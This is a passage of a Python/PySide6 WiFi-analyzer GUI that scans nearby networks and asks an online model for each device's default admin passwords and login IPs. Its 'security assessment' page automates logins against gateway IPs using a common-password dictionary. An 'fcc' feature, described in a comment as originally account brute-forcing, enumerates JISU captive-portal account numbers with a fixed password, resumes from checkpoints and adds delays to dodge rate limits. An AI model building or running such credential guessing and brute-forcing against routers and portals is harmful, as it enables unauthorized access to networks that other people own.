        self.dev_table.itemDoubleClicked.connect(self._dev_double_unselect)
        lay.addWidget(self.dev_table, 3)

        # 历史离线设备表（扫描过但当前不在线）
        offcap = QLabel("历史离线设备（扫描过但当前不在线）")
        offcap.setStyleSheet("font-size: 14px; font-weight: 700; color: #8b93a7;")
        lay.addWidget(offcap)
        self.dev_table_off = QTableWidget(0, 5)
        self.dev_table_off.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "频段", "加密", "最后可见"])
        self.dev_table_off.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.dev_table_off.setSelectionMode(QAbstractItemView.ExtendedSelection)
        self.dev_table_off.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.dev_table_off.verticalHeader().setVisible(False)
        self.dev_table_off.horizontalHeader().setStretchLastSection(True)
        self.dev_table_off.horizontalHeader().setSectionResizeMode(
            0, QHeaderView.Stretch)
        self.dev_table_off.setColumnWidth(1, 190)
        self.dev_table_off.setColumnWidth(2, 70)
        self.dev_table_off.setColumnWidth(4, 110)
        self.dev_table_off.itemClicked.connect(self._dev_click_keep)
        self.dev_table_off.itemDoubleClicked.connect(self._dev_double_unselect)
        lay.addWidget(self.dev_table_off, 2)
        self._dev_suppress_click = False

        # 操作与结果
        orow = QHBoxLayout()
        self.ai_state = QLabel("就绪")
        self.ai_state.setObjectName("muted")
        orow.addWidget(self.ai_state)
        orow.addStretch(1)
        btn_ai = QPushButton("使用在线模型识别选中设备")
        btn_ai.setObjectName("primary")
        btn_ai.clicked.connect(self.run_device_ai)
        orow.addWidget(btn_ai)
        lay.addLayout(orow)

        self.ai_result = QTextEdit()
        self.ai_result.setReadOnly(True)
        self.ai_result.setPlaceholderText("识别结果将在此显示…")
        self.ai_result.setMinimumHeight(180)
        lay.addWidget(self.ai_result, 1)

        return page

    def refresh_devices(self):
        on_rows, off_rows = [], []
        try:
            conn = db_connect(self.db_path)
            on_rows = conn.execute(
                "SELECT ssid, bssid, band, channel, security, phy_mode, rssi "
                "FROM networks WHERE is_present=1 ORDER BY rssi DESC").fetchall()
            off_rows = conn.execute(
                "SELECT ssid, bssid, band, channel, security, phy_mode, "
                "COALESCE(last_seen,'') FROM networks "
                "WHERE is_present=0 ORDER BY last_seen DESC").fetchall()
            conn.close()
        except sqlite3.Error:
            pass
        # 缓存与表格行号一一对应的完整数据，供识别分析使用
        self.dev_rows = on_rows
        self.dev_table.setRowCount(0)
        for r in on_rows:
            i = self.dev_table.rowCount()
            self.dev_table.insertRow(i)
            for j, v in enumerate(r[:5]):
                self.dev_table.setItem(i, j, QTableWidgetItem(str(v or "")))
        self.dev_rows_off = off_rows
        self.dev_table_off.setRowCount(0)
        for r in off_rows:
            i = self.dev_table_off.rowCount()
            self.dev_table_off.insertRow(i)
            for j, v in enumerate(r[:5]):
                self.dev_table_off.setItem(i, j, QTableWidgetItem(str(v or "")))

    def _dev_click_keep(self, item):
        """单击：保持/增加该行选中（不做切换取消）。"""
        table = self.sender()
        if table is None or self._dev_suppress_click:
            return
        table.selectionModel().select(
            table.model().index(item.row(), 0),
            QItemSelectionModel.Select | QItemSelectionModel.Rows)

    def _dev_double_unselect(self, item):
        """双击：取消该行选中。
        双击会先触发 itemClicked 再触发 itemDoubleClicked，这里延迟一拍执行取消，
        并抑制随后的 click 保持逻辑，确保最终状态为取消。"""
        table = self.sender()
        if table is None:
            return
        self._dev_suppress_click = True

        def do_unselect():
            table.selectionModel().select(
                table.model().index(item.row(), 0),
                QItemSelectionModel.Deselect | QItemSelectionModel.Rows)
            self._dev_suppress_click = False

        QTimer.singleShot(0, do_unselect)

    def run_device_ai(self):
        sel = sorted({it.row() for it in self.dev_table.selectedItems()})
        sel_off = sorted({it.row() for it in self.dev_table_off.selectedItems()})
        if not sel and not sel_off:
            QMessageBox.information(self, "提示", "请先在列表中选择一个或多个网络。")
            return
        cfg = load_config()
        if not cfg.get("api_key"):
            QMessageBox.warning(
                self, "缺少配置",
                "尚未配置 API Key，请先到「设置」页填写在线模型 API Key。")
            return
        nets = []
        rows = getattr(self, "dev_rows", []) or []
        if not rows or self.dev_table.rowCount() != len(rows):
            # 缓存与表格不一致（如从未刷新），按同序重查
            try:
                conn = db_connect(self.db_path)
                rows = conn.execute(
                    "SELECT ssid, bssid, band, channel, security, phy_mode, rssi "
                    "FROM networks WHERE is_present=1 ORDER BY rssi DESC").fetchall()
                conn.close()
            except sqlite3.Error as e:
                self.sig_ai_result.emit(f"读取数据库失败: {e}")
                return
        for idx in sel:
            ssid, bssid, band, channel, security, phy, rssi = rows[idx]
            nets.append({
                "ssid": ssid or "(隐藏网络)",
                "bssid": bssid, "band": band, "channel": channel,
                "security": security, "phy": phy, "rssi": rssi,
            })
        # 离线设备选中行
        rows_off = getattr(self, "dev_rows_off", []) or []
        if not rows_off or self.dev_table_off.rowCount() != len(rows_off):
            try:
                conn = db_connect(self.db_path)
                rows_off = conn.execute(
                    "SELECT ssid, bssid, band, channel, security, phy_mode, "
                    "COALESCE(last_seen,'') FROM networks "
                    "WHERE is_present=0 ORDER BY last_seen DESC").fetchall()
                conn.close()
            except sqlite3.Error as e:
                self.sig_ai_result.emit(f"读取数据库失败: {e}")
                return
        for idx in sel_off:
            ssid, bssid, band, channel, security, phy, _ = rows_off[idx]
            nets.append({
                "ssid": ssid or "(隐藏网络)",
                "bssid": bssid, "band": band, "channel": channel,
                "security": security, "phy": phy, "rssi": None,
            })

        # 经验库命中检查：已识别过的 BSSID 不再调用 API
        known = self._knowledge_lookup([n["bssid"] for n in nets])
        cached = [n for n in nets if n["bssid"] in known]
        todo = [n for n in nets if n["bssid"] not in known]
        if cached:
            lines = [self._format_knowledge_row(n, known[n["bssid"]], "经验库")
                     for n in cached]
            text = "\n\n".join(lines)
        else:
            text = "（选中的设备均无经验库记录）"
        if todo:
            self.ai_state.setText("分析中…")
            self.ai_state.setStyleSheet("color: #fbbf24;")
            self.sig_ai_result.emit(
                f"正在调用在线模型分析 {len(todo)} 台设备"
                f"（{len(cached)} 台命中经验库）…")

            def work():
                try:
                    # 在线检索 OUI 厂商（真实联网），供模型增强推断
                    for n in todo:
                        ov = self._oui_online_lookup(n["bssid"])
                        if ov:
                            n["oui_vendor"] = ov
                    result = self._ai_call(cfg, todo)
                    entries = self._parse_ai_json(result)
                    self._knowledge_save(entries)
                    new_lines = [self._format_knowledge_row(
                        self._find_net(e, todo), e, "在线模型")
                        for e in entries]
                    merged = "\n\n".join(
                        ([text] if text != "（选中的设备均无经验库记录）"
                         else []) + new_lines)
                except Exception as e:  # noqa: BLE001
                    merged = f"识别失败: {e}"
                self.sig_ai_result.emit(merged)
                self.sig_ai_state.emit("就绪", "#8b93a7")

            threading.Thread(target=work, daemon=True).start()
        else:
            self.sig_ai_result.emit(text)
            self.sig_ai_state.emit(
                f"全部命中经验库（{len(cached)} 台），未调用 API", "#34d399")

    def _find_net(self, entry, nets):
        for n in nets:
            if n["bssid"] == entry.get("bssid"):
                return n
        return entry

    def _oui_online_lookup(self, bssid):
        """通过在线 OUI 数据库（macvendors.com）联网检索 MAC 前缀归属厂商。
        失败时返回 None，不影响整体流程。"""
        try:
            oui = bssid.replace(":", "").upper()[:6]
            req = urllib.request.Request(
                "https://api.macvendors.com/" + oui,
                headers={"User-Agent": "wifi-analyzer/1.0"})
            with urllib.request.urlopen(req, timeout=10) as resp:
                if resp.status == 200:
                    vendor = resp.read().decode("utf-8", "replace").strip()
                    return vendor or None
        except Exception:  # noqa: BLE001
            pass
        return None

    def _format_knowledge_row(self, net, k, source):
        return (
            f"**{net['ssid']}**  ({net['bssid']})  `{source}`\n"
            f"- 厂商: {k.get('vendor') or '未知'}\n"
            f"- 型号: {k.get('model') or '未知'}\n"
            f"- 设备类型: {k.get('device_type') or '未知'}\n"
            f"- 默认账号: {k.get('default_username') or '未获取'}\n"
            f"- 默认密码: {k.get('default_password') or '未获取'}\n"
            f"- 登录IP: {k.get('login_ip') or '未获取'}\n"
            f"- 置信度: {k.get('confidence') or '未知'}\n"
            f"- 判断依据: {k.get('basis') or '—'}")

    @staticmethod
    def _knowledge_ensure_cols(conn):
        """确保 device_knowledge 表存在且包含所需列（兼容旧表迁移）。"""
        conn.execute(
            "CREATE TABLE IF NOT EXISTS device_knowledge ("
            "bssid TEXT PRIMARY KEY, ssid TEXT, band TEXT, vendor TEXT, "
            "model TEXT, device_type TEXT, default_username TEXT, "
            "default_password TEXT, login_ip TEXT, confidence TEXT, basis TEXT, "
            "raw TEXT, created_at TEXT)")
        cols = {r[1] for r in conn.execute("PRAGMA table_info(device_knowledge)")}
        if "default_username" not in cols:
            conn.execute("ALTER TABLE device_knowledge ADD COLUMN default_username TEXT")
        if "default_password" not in cols:
            conn.execute("ALTER TABLE device_knowledge ADD COLUMN default_password TEXT")
        if "login_ip" not in cols:
            conn.execute("ALTER TABLE device_knowledge ADD COLUMN login_ip TEXT")

    def _knowledge_lookup(self, bssids):
        if not bssids:
            return {}
        out = {}
        try:
            conn = db_connect(self.db_path)
            self._knowledge_ensure_cols(conn)
            rows = conn.execute(
                "SELECT bssid, ssid, band, vendor, model, device_type, "
                "default_username, default_password, login_ip, confidence, basis, "
                "raw FROM device_knowledge "
                "WHERE bssid IN (%s)"
                % ",".join("?" * len(bssids)), list(bssids)).fetchall()
            conn.close()
            for r in rows:
                out[r[0]] = {
                    "ssid": r[1], "band": r[2], "vendor": r[3],
                    "model": r[4], "device_type": r[5],
                    "default_username": r[6],
                    "default_password": r[7], "login_ip": r[8],
                    "confidence": r[9], "basis": r[10], "raw": r[11],
                }
        except sqlite3.Error:
            pass
        return out

    def _knowledge_save(self, entries):
        try:
            conn = db_connect(self.db_path)
            self._knowledge_ensure_cols(conn)
            now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            for e in entries:
                conn.execute(
                    "INSERT OR REPLACE INTO device_knowledge "
                    "(bssid, ssid, band, vendor, model, device_type, "
                    "default_username, default_password, login_ip, confidence, "
                    "basis, raw, created_at) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)",
                    (e.get("bssid"), e.get("ssid"), e.get("band"),
                     e.get("vendor"), e.get("model"), e.get("device_type"),
                     e.get("default_username"), e.get("default_password"),
                     e.get("login_ip"), e.get("confidence"), e.get("basis"),
                     e.get("raw", ""), now))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _parse_ai_json(self, text):
        """从模型返回文本中提取 JSON 数组（容忍 markdown 代码块包裹）。"""
        t = text.strip()
        m = re.search(r"```(?:json)?\s*(\[[\s\S]*?\])\s*```", t)
        if m:
            t = m.group(1)
        start = t.find("[")
        end = t.rfind("]")
        if start != -1 and end > start:
            t = t[start:end + 1]
        data = json.loads(t)
        if not isinstance(data, list):
            raise ValueError("返回内容不是数组")
        out = []
        for it in data:
            if isinstance(it, dict) and it.get("bssid"):
                it = {k: (str(v) if v is not None else "") for k, v in it.items()}
                out.append(it)
        return out

    def _ai_call(self, cfg, nets):
        prompt = (
            "你是一名无线网络安全与设备识别专家。以下是从 802.11 扫描中收集到的"
            "无线网络设备信息。请基于 MAC 地址 OUI 前缀、SSID 命名规律、频段、"
            "加密方式与信号特征，识别每个设备最可能的厂商、设备类型（如路由器/"
            "手机热点/摄像头/智能家居网关等）与具体型号。\n\n"
            "特别说明：\n"
            "1. 网络数据中的 \"oui_vendor\" 字段表示该 MAC 前缀已通过在线 OUI 数据库"
            "联网检索确认归属厂商，请直接采信为厂商。\n"
            "2. 当 oui_vendor 存在时，请结合你对该厂商产品线、命名规律与公开资料的"
            "了解，尽力推断具体型号、设备类型；若 oui_vendor 缺失或未匹配，请给出"
            "基于最相近 OUI 段或 SSID 特征的候选厂商列表。\n"
            "3. 请同时给出该设备厂商/型号最常见的默认管理账号与默认管理密码"
            "（如 admin/admin、默认口令字典中的典型值）；若不确定，给出可能账号/密码"
            "列表并标注【需人工核实】。另给出该设备最常见的登录验证 IP 或管理地址"
            "（如 192.168.1.1、1.1.1.5）；若不确定留空。\n"
            "4. 判断依据中请说明你是如何得出结论的（OUI 匹配/SSID 规律/公开资料联想）。\n\n"
            "网络数据(JSON):\n" + json.dumps(nets, ensure_ascii=False, indent=2) +
            "\n\n仅输出 JSON 数组（不要输出任何解释文字或 Markdown 代码块标记），"
            "数组元素格式：\n"
            '[{"bssid":"<原BSSID>","ssid":"<原SSID>","band":"<原band>",'
            '"vendor":"<推测厂商>","model":"<推测型号>","device_type":"<设备类型>",'
            '"default_username":"<默认管理账号，多个用;分隔>",'
            '"default_password":"<默认管理密码，多个用;分隔>",'
            '"login_ip":"<登录验证IP或管理地址>",'
            '"confidence":"高|中|低","basis":"<判断依据，简短>"}]\n'
            "无法确定时字段留空字符串。"
        )
        payload = {
            "model": cfg["model"],
            "messages": [
                {"role": "system", "content":
                 "你是严谨的设备识别分析助手，仅根据提供的数据推断，不臆造，"
                 "输出严格遵守用户要求的 JSON 格式。"},
                {"role": "user", "content": prompt},
            ],
            "temperature": 0.3,
            "max_tokens": 2000,
            "stream": False,
        }
        url = cfg["base_url"].rstrip("/") + "/chat/completions"
        req = urllib.request.Request(
            url, data=json.dumps(payload).encode("utf-8"),
            headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {cfg['api_key']}",
            }, method="POST")
        with urllib.request.urlopen(req, timeout=120) as resp:
            data = json.loads(resp.read().decode("utf-8", "replace"))
        return data["choices"][0]["message"]["content"].strip()

    def _build_security_page(self):
        page = QWidget()
        lay = QVBoxLayout(page)
        lay.setContentsMargins(16, 14, 16, 14)
        lay.setSpacing(12)

        head = QHBoxLayout()
        title = QLabel("安全评估")
        title.setStyleSheet("font-size: 22px; font-weight: 700; color: #a5b4fc;")
        sub = QLabel("上栏: 在线网络评估；下栏左侧: agent 自动登录验证（仅授权设备）；"
                     "下栏右侧: 安全评论与操作记录。")
        sub.setObjectName("muted")
        head.addWidget(title)
        head.addSpacing(12)
        head.addWidget(sub)
        head.addStretch(1)
        btn_refresh = QPushButton("刷新评估")
        btn_refresh.clicked.connect(self.refresh_security)
        head.addWidget(btn_refresh)
        btn_export = QPushButton("导出报告")
        btn_export.clicked.connect(self.export_security_report)
        head.addWidget(btn_export)
        lay.addLayout(head)

        # —— 上栏：在线网络风险概览 ——
        self.sec_summary = QLabel("加载中…")
        self.sec_summary.setWordWrap(True)
        self.sec_summary.setStyleSheet(
            "background: #171c27; border: 1px solid #232a3a; border-radius: 10px;"
            "padding: 10px 14px; font-size: 13px;")
        lay.addWidget(self.sec_summary)

        self.sec_table = QTableWidget(0, 7)
        self.sec_table.setHorizontalHeaderLabels(
            ["SSID", "BSSID", "频段", "加密", "信号", "风险等级", "评估依据"])
        self.sec_table.setSelectionBehavior(QAbstractItemView.SelectRows)
        self.sec_table.setSelectionMode(QAbstractItemView.SingleSelection)
        self.sec_table.setEditTriggers(QAbstractItemView.NoEditTriggers)
        self.sec_table.verticalHeader().setVisible(False)
        self.sec_table.horizontalHeader().setSectionResizeMode(
            6, QHeaderView.Stretch)
        self.sec_table.setColumnWidth(0, 160)
        self.sec_table.setColumnWidth(1, 175)
        self.sec_table.setColumnWidth(2, 70)
        self.sec_table.setColumnWidth(3, 110)
        self.sec_table.setColumnWidth(4, 70)
        self.sec_table.setColumnWidth(5, 80)
        # 同名合并所需的行映射：表格行 → 结果索引 / 所属 SSID
        self.sec_row_map = []      # 成员行为 sec_results 索引，分组行为 None
        self.sec_row_group = []    # 分组行为 SSID，成员行为 None
        self.sec_expanded = set()  # 已展开的 SSID 集合
        self.sec_table.cellClicked.connect(self._on_sec_cell_click)
        self.sec_table.itemSelectionChanged.connect(self._on_sec_select)
        lay.addWidget(self.sec_table, 3)
        # 评估详情放表格下方整行显示，避免右栏过窄把文字挤成竖排
        self.sec_detail = QLabel("")
        self.sec_detail.setObjectName("muted")
        self.sec_detail.setWordWrap(True)
        self.sec_detail.setMaximumHeight(56)
        lay.addWidget(self.sec_detail)

        # —— 下栏：左=内嵌浏览器(agent 登录)  右=评论+操作记录 ——
        split = QSplitter(Qt.Horizontal)
        split.setChildrenCollapsible(False)

        left = QWidget()
        ll = QVBoxLayout(left)
        ll.setContentsMargins(0, 0, 8, 0)
        ll.setSpacing(8)

        tool = QHBoxLayout()
        tool.addWidget(QLabel("授权设备:"))
        self.sec_device = QComboBox()
        self.sec_device.setMinimumWidth(220)
        self._sec_reload_devices()
        tool.addWidget(self.sec_device, 1)
        btn_go = QPushButton("打开管理页")
        btn_go.clicked.connect(self._sec_open_web)
        tool.addWidget(btn_go)
        btn_login = QPushButton("自动登录验证")
        btn_login.setObjectName("primary")
        btn_login.clicked.connect(self._sec_agent_login)
        tool.addWidget(btn_login)
        btn_allow = QPushButton("加入白名单")
        btn_allow.clicked.connect(self._sec_authorize_selected)
        tool.addWidget(btn_allow)
        # 自动切换 WiFi 开关（默认关闭，避免意外断开开发板连接）
        self.sec_auto_wifi = QCheckBox("自动切换WiFi")
        self.sec_auto_wifi.setChecked(False)
        self.sec_auto_wifi.setToolTip(
            "勾选后：目标网络不可达时自动切换电脑 WiFi 到目标网络；默认关闭")
        tool.addWidget(self.sec_auto_wifi)
        ll.addLayout(tool)

        # 第二行：fcc 参数 + 同名合并，避免与上一行挤在一起
        tool2 = QHBoxLayout()
        tool2.setContentsMargins(0, 0, 0, 0)
        # fcc（原撞号）：04311180+8位数字 / 000000，需口令启用，默认不触发
        tool2.addWidget(QLabel("fcc:"))
        self.jisu_mode = QComboBox()
        self.jisu_mode.addItems(["随机", "递增"])
        self.jisu_mode.setFixedWidth(66)
        self.jisu_mode.setToolTip(
            "随机：8 位每位等概率随机生成，已试号码不重复（推荐）\n"
            "递增：从起始编号开始顺序枚举")
        tool2.addWidget(self.jisu_mode)
        self.jisu_start = QLineEdit("00000000")
        self.jisu_start.setFixedWidth(90)
        self.jisu_start.setToolTip("账号起始编号（8 位数字），账号 = 04311180 + 编号")
        self.jisu_start.setEnabled(False)
        self.jisu_mode.currentTextChanged.connect(
            lambda t: self.jisu_start.setEnabled(not t.startswith("随机")))
        tool2.addWidget(self.jisu_start)
        self.jisu_count = QSpinBox()
        self.jisu_count.setRange(1, 5000)
        self.jisu_count.setValue(200)
        self.jisu_count.setFixedWidth(70)
        self.jisu_count.setToolTip("本次尝试数量（每次约 3 秒）")
        tool2.addWidget(self.jisu_count)
        self.jisu_interval = QSpinBox()
        self.jisu_interval.setRange(0, 10)
        self.jisu_interval.setValue(0)
        self.jisu_interval.setSuffix(" s")
        self.jisu_interval.setFixedWidth(66)
        self.jisu_interval.setToolTip("每次失败后的额外等待时间，降低 Portal 限流概率")
        tool2.addWidget(self.jisu_interval)
        btn_jisu = QPushButton("fcc")
        btn_jisu.setToolTip(
            "fcc：按账号 04311180+起始编号、口令 000000 逐个尝试 JISU Portal 登录；\n"
            "需输入启用口令（默认 000000，可在 config.json 的 fcc_password 修改）；\n"
            "自动从上次断点续撞，不重复尝试；命中即写入经验库并同步到同名 SSID；\n"
            "点击开始，再点停止")
        btn_jisu.clicked.connect(self._jisu_brute_start)
        tool2.addWidget(btn_jisu)
        # 同名合并：同 SSID 的多个接入点折叠成一行，展开后可手动选具体设备/IP
        self.sec_group = QCheckBox("同名合并")
        self.sec_group.setChecked(True)
        self.sec_group.setToolTip(
            "同 SSID 的多个接入点折叠为一行；点击行首 ▶/▼ 展开或收起。\n"
            "展开后选中具体接入点，即使用该设备的登录 IP 验证。")
        self.sec_group.toggled.connect(lambda _: self._sec_render())
        tool2.addWidget(self.sec_group)
        tool2.addStretch(1)
        ll.addLayout(tool2)

        # 浏览器视图
        if HAVE_WEBENGINE:
            self.web = QWebEngineView()
            self.web.setUrl(_qurl_about_blank())
            try:
                from PySide6.QtWebEngineCore import QWebEngineProfile
                settings = QWebEngineProfile.defaultProfile().settings()
            except Exception:  # noqa: BLE001
                settings = None
            if settings is not None:
                settings.setAttribute(
                    QWebEngineSettings.WebAttribute.JavascriptEnabled, True)
                settings.setAttribute(
                    QWebEngineSettings.WebAttribute.LocalContentCanAccessRemoteUrls, True)
            ll.addWidget(self.web, 1)
        else:
            self.web = None
            ll.addWidget(self._muted(
                "QtWebEngine 未安装，浏览器区不可用。\n"
                "运行: venv\\Scripts\\python.exe -m pip install "
                "PySide6-WebEngine==6.12.0.140"))
        split.addWidget(left)

        right = QWidget()
        right.setMinimumWidth(300)
        rl = QVBoxLayout(right)
        rl.setContentsMargins(8, 0, 0, 0)
        rl.setSpacing(8)
        cap_l = QLabel("操作记录")
        cap_l.setStyleSheet("font-size: 14px; font-weight: 700; color: #a5b4fc;")
        rl.addWidget(cap_l)
        self.sec_log = QTextEdit()
        self.sec_log.setReadOnly(True)
        # 限制日志块数，避免长时间运行后控件持续膨胀导致界面卡顿
        try:
            self.sec_log.setMaximumBlockCount(800)
        except AttributeError:
            pass
        self.sec_log.setStyleSheet(
            "background:#0e1220; color:#c9d1e8; border:1px solid #232a3a;"
            "border-radius:8px; padding:8px; font-family:Consolas,monospace;")
        rl.addWidget(self.sec_log, 2)
        split.addWidget(right)

        split.setStretchFactor(0, 3)
        split.setStretchFactor(1, 2)
        split.setSizes([620, 320])
        lay.addWidget(split, 5)

        return page

    # ---- 安全评估 agent：授权设备登录验证 ----
    def _sec_authorized_list(self):
        cfg = load_config()
        return cfg.get("allowed_devices", [])

    def _sec_reload_devices(self):
        """刷新授权设备下拉框。"""
        cur = self.sec_device.currentText()
        self.sec_device.clear()
        for d in self._sec_authorized_list():
            self.sec_device.addItem(f"{d.get('name','')} · {d.get('ip','')}")
        if self.sec_device.count() == 0:
            self.sec_device.addItem("（无授权设备，请先加入白名单）")
        else:
            idx = self.sec_device.findText(cur)
            if idx >= 0:
                self.sec_device.setCurrentIndex(idx)

    def _sec_authorize_selected(self):
        """把当前选中的在线网络加入授权设备白名单。"""
        r, idx = self._sec_selected_result(pick=True)
        if r is None:
            self._sec_log_line("未选择网络，无法加入白名单")
            return
        ssid, bssid = r[0], r[1]
        ip, ok = QInputDialog.getText(
            self, "加入授权白名单",
            f"设备: {ssid} ({bssid})\n管理界面 IP 地址(网关):")
        if not ok or not ip.strip():
            return
        cfg = load_config()
        devs = cfg.setdefault("allowed_devices", [])
        for d in devs:
            if d.get("ip") == ip.strip():
                self._sec_log_line(f"{ip} 已在白名单中")
                return
        devs.append({"name": ssid or bssid, "ip": ip.strip(),
                     "bssid": bssid, "ssid": ssid})
        save_config(cfg)
        self._sec_reload_devices()
        self._sec_log_line(f"已授权 {ssid} → http://{ip.strip()}/")

    def _sec_open_web(self):
        """在左侧内嵌浏览器打开管理页（优先经验库登记的登录地址/Portal URL）。"""
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        ssid, bssid = "", ""
        r, _ = self._sec_selected_result(pick=True)
        if r:
            ssid = r[0] or ""
            bssid = r[1] or ""
        if not bssid and self.sec_device.currentText():
            # 未选中表格行时，跟随「授权设备」下拉框的 IP
            ssid = ssid or self.sec_device.currentText().split(" · ")[0]
        target = self._sec_known_login_ip(bssid, ssid) if (bssid or ssid) else None
        if not target:
            target = self._sec_current_ip()
        if not target:
            self._sec_log_line("请先选择授权设备或加入白名单")
            return
        url = to_admin_url(target)
        self.web.setUrl(_qurl(url))
        self._sec_log_line(f"[浏览器] 打开管理页 {url}")

    def _sec_current_ip(self):
        txt = self.sec_device.currentText()
        for d in self._sec_authorized_list():
            if txt.startswith(f"{d.get('name','')} · {d.get('ip','')}"):
                return d.get("ip")
        # 支持直接输入 IP 或完整 Portal URL
        if is_portal_url(txt):
            return txt.strip()
        if txt and txt.count(".") == 3 and txt.replace(".", "").isdigit():
            return txt
        return None

    def _sec_known_login_ip(self, bssid, ssid=""):
        """从经验库读取该网络的登录地址（支持完整 Portal URL）。

        优先按 BSSID 精确匹配；未命中时按 SSID 回退——同一 SSID 下往往有
        几十个 BSSID，只有部分记录配置了登录地址（如 JISU 系列企业 AP）。
        """
        try:
            conn = db_connect(self.db_path)
            row = None
            if bssid:
                row = conn.execute(
                    "SELECT login_ip FROM device_knowledge WHERE bssid=?",
                    (bssid,)).fetchone()
            if not (row and row[0]) and ssid:
                row = conn.execute(
                    "SELECT login_ip FROM device_knowledge WHERE ssid=? AND "
                    "IFNULL(login_ip,'')<>'' ORDER BY created_at DESC LIMIT 1",
                    (ssid,)).fetchone()
            conn.close()
            if row and row[0]:
                ip = str(row[0]).strip()
                if is_portal_url(ip):
                    return ip
                if (ip and ip.count(".") == 3 and ip.replace(".", "").isdigit()
                        and not is_cdn_placeholder_ip(ip)):
                    return ip
        except sqlite3.Error:
            pass
        return None

    def _sec_local_gateway(self):
        """推断当前网卡所在子网的网关地址（通常为网段 .1）。"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            try:
                s.connect(("8.8.8.8", 80))
                local = s.getsockname()[0]
            finally:
                s.close()
            if local.count(".") == 3 and not local.startswith("127."):
                return local.rsplit(".", 1)[0] + ".1"
        except OSError:
            pass
        return None

    def _sec_candidate_ips(self, bssid, ssid=""):
        """汇总该网络可能的登录验证 IP，供陌生网络逐个尝试。

        顺序：经验库记录 > 白名单/手动输入 > 当前网段网关 > 常见管理地址。
        会排除开发板自身的地址，避免把开发板管理页误认为目标网络。
        """
        board_ip = (self.board_host.text().strip()
                    if hasattr(self, "board_host") else "") or "192.168.4.1"
        target = (ssid or "").strip().lower()
        raw = [self._sec_known_login_ip(bssid, ssid),
               self._sec_current_ip(),
               self._sec_local_gateway(),
               "192.168.1.1", "192.168.0.1", "192.168.8.1",
               "192.168.31.1", "10.0.0.1", "192.168.4.1"]
        ips, seen = [], set()
        for ip in raw:
            if not ip:
                continue
            ip = str(ip).strip()
            if ip in seen:
                continue
            if is_portal_url(ip):
                host = host_of(ip)
                # 完整 Portal URL（如 /ac_portal/.../pc.html）即使主机是 CDN 段也保留
                if not host:
                    continue
            else:
                if ip.count(".") != 3 or not ip.replace(".", "").isdigit():
                    continue
                host = ip
                # 排除公共 DNS/CDN 地址（裸 IP 直连只会返回 Cloudflare Error 1003）
                if is_cdn_placeholder_ip(ip):
                    continue
            # 目标网络不是开发板热点时，排除开发板地址
            if host == board_ip and target != BOARD_SSID.lower():
                continue
            seen.add(ip)
            ips.append(ip)
        return ips

    def _sec_tcp_probe(self, ip, timeout=2):
        """探测候选地址（IP 或 Portal URL）的 Web 管理端口是否可达。"""
        try:
            s = socket.create_connection((host_of(ip) or ip, 80), timeout=timeout)
            s.close()
            return True
        except OSError:
            return False

    def _sec_first_reachable(self, ips, timeout=2):
        """按顺序返回第一个可达的登录地址。"""
        for ip in ips or []:
            if self._sec_tcp_probe(ip, timeout):
                return ip
        return None

    def _sec_probe_candidates(self):
        """后台线程：逐个探测候选登录 IP，找到可达地址后继续登录验证。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        bad = st.get("bad_ips") or []
        for ip in st.get("ips", []):
            if ip in bad:
                continue
            if self._sec_tcp_probe(ip):
                st["ip"] = ip
                self._sec_log_line(f"[agent] 使用可达登录地址 {to_admin_url(ip)}")
                self.sig_sec_probe.emit(True)
                return
            self._sec_log_line(f"[agent] {ip} 不可达，尝试下一个候选地址")
        self._sec_log_line("[agent] 所有候选登录地址均不可达")
        self.sig_sec_probe.emit(False)

    def _sec_candidate_creds(self, row):
        """候选凭证：同名已验证账号优先，否则取全局经验模型（失败删除/成功保留）。"""
        ssid = (self.sec_results[row][0] or "")
        # 同名 SSID 下已验证可用的账号：优先且仅使用它
        confirmed = self._sec_confirmed_creds(ssid)
        if confirmed:
            self._sec_creds_source = "经验库已验证账号"
            return confirmed[:12]
        # 其余情况统一走全局经验模型：失败即删除、成功即保留
        self._cred_exp_sync()
        self._sec_creds_source = "全局经验模型"
        return self._cred_exp_candidates(12)

    def _sec_confirmed_creds(self, ssid):
        """读取同名 SSID 下经验库已验证可用的账号/口令。"""
        try:
            conn = db_connect(self.db_path)
            rows = conn.execute(
                "SELECT DISTINCT default_username, default_password "
                "FROM device_knowledge WHERE lower(ssid)=lower(?) "
                "AND confidence='confirmed' "
                "AND IFNULL(default_username,'')<>''", (ssid,)).fetchall()
            conn.close()
            return [(str(r[0]), str(r[1] or "")) for r in rows]
        except sqlite3.Error:
            return []

    # ---------- 全局经验模型：失败即删除、成功即保留 ----------
    @staticmethod
    def _cred_split(v):
        """拆分经验库里的多值字段，过滤空值与人工待核实标记。"""
        out = []
        for x in str(v or "").replace("；", ";").split(";"):
            x = x.strip()
            if not x or "人工核实" in x or x.lower() == "none":
                continue
            out.append(x)
        return out

    @staticmethod
    def _cred_exp_ensure(conn):
        conn.execute(
            "CREATE TABLE IF NOT EXISTS cred_experience ("
            "username TEXT NOT NULL, password TEXT NOT NULL, "
            "status TEXT NOT NULL DEFAULT 'new', "
            "ok_count INTEGER NOT NULL DEFAULT 0, "
            "last_ssid TEXT, updated_at TEXT, "
            "PRIMARY KEY (username, password))")

    def _cred_exp_sync(self):
        """把内置字典与经验库已有账号并入全局经验模型。

        已成功过的组合标记为 ok 并排在候选最前；历史失败台账中的组合不再进入。
        """
        users = ["admin", "root", "user", "guest"]
        pws = ["admin", "admin123", "12345678", "123456", "password",
               "88888888", "00000000", "admin888", "1234567890", ""]
        combos = [(u, p) for u in users for p in pws]
        confirmed = []
        try:
            conn = db_connect(self.db_path)
            self._cred_exp_ensure(conn)
            try:
                failed = {(str(r[0]), str(r[1])) for r in conn.execute(
                    "SELECT username, password FROM sec_failed_creds")}
            except sqlite3.Error:
                failed = set()
            for u, p, conf in conn.execute(
                    "SELECT default_username, default_password, confidence "
                    "FROM device_knowledge").fetchall():
                us, ps = self._cred_split(u), self._cred_split(p)
                if conf == "confirmed" and len(us) == 1 and len(ps) == 1:
                    confirmed.append((us[0], ps[0]))
